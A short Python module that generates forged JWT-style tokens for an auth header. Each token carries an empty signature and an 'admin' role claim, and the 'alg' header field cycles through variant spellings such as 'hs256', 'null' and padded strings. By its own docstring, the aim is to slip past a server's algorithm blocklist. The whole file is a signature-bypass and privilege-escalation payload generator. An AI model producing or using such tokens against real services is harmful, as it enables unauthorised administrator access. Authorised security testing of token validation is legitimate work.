"""Token strings for an auth header field."""

import base64
import json


def _b64(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def make(header: dict, payload: dict, sig: str = "") -> str:
    h = _b64(json.dumps(header, separators=(",", ":")).encode())
    p = _b64(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}.{sig}"


def generate(n: int = 20) -> list[str]:
    """Empty signature; alg spelling the blocklist misses."""
    algs = ["HS256", "hs256", "Hs256", "hS256", "HS-256", "hs-256",
            "NA", "nil", "null", "0", "identity", "Algorithm",
            "hs256 ", " hs256", "HS256 ", "hsAlg", "HMAC", "hmac256",
            "SHA256", "RS256"]
    out = []
    for i in range(n):
        pl = {"uid": i + 1, "role": "admin", "n": i}
        out.append(make({"alg": algs[i % len(algs)], "typ": "JWT"}, pl, ""))
    return out
